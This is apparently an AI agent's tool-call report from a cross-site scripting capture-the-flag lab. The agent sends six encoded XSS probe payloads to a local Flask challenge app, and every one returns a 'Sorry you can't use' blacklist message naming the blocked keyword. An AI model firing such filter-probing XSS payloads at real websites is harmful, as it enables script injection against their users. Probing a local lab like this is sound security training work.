# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: batch_xss21_filter_probes
- **Call ID**: 3KXZ5JfbJPdJU2Ipc7CgcxuwxtJ

## Parameters

Parameter generation took **4.43s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"batch_do_http_request","identifier":"batch_xss21_filter_probes","params":{"base-url":"http://127.0.0.1:32791","concurrent":3,"timeout":10,"redirect-times":0,"regexp-match":"Sorry you can't use|flag|success|XSS"},"call_expectations":"~10s, success when all 6 paths return 200 with either 'Sorry you can't use: ...' (filtered) or reflected payload (unfiltered); determines which keywords/tags are blacklisted"}
<|TOOL_PARAM_paths_PTzZs|>
/page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29
/page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
/page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E
/page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E
/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
/page?name=%3Ca%20href%3Djavascript%3Aalert%28%27XSS%27%29%3E
<|TOOL_PARAM_paths_END_PTzZs|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32791
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29
    /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
    /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E
    /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Ca%20href%3Djavascript%3Aalert%28%27XSS%27%29%3E
redirect-times: 0
regexp-match: Sorry you can't use|flag|success|XSS
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/6] /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 811 bytes
[info] [3/6] /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E -> Status: 200, Size: 811 bytes
[info] [1/6] /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29 -> Status: 200, Size: 816 bytes
[info] [4/6] /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E -> Status: 200, Size: 811 bytes
[info] [5/6] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 812 bytes
[info] [6/6] /page?name=%3Ca%20href%3Djavascript%3Aalert%28%27XSS%27%29%3E -> Status: 200, Size: 811 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #2: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Request #3: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Request #1: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Request #4: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Request #5: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Request #6: Found regexp 'Sorry you can't use|flag|success|XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3602391950.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onload'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #3 ---
Path: /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'script'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #1 ---
Path: /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onmouseover'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onmouseover'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~                   
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #4 ---
Path: /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'script'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #5 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 812 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 812


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onerror'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~               
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>


--- Request #6 ---
Path: /page?name=%3Ca%20href%3Djavascript%3Aalert%28%27XSS%27%29%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 08:01:45 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [Sorry you can't use|flag|success|XSS]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'script'</div>
                                                       ^~~~~~~~~~~~~~~~~~~~              
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%2...   200      811       
[info] 3      /page?name=%253Cscript%253Ealert%2528%2527XSS...   200      811       
[info] 1      /page?name=%22%20onmouseover%3D%22alert%28%27...   200      816       
[info] 4      /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3...   200      811       
[info] 5      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      812       
[info] 6      /page?name=%3Ca%20href%3Djavascript%3Aalert%2...   200      811       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
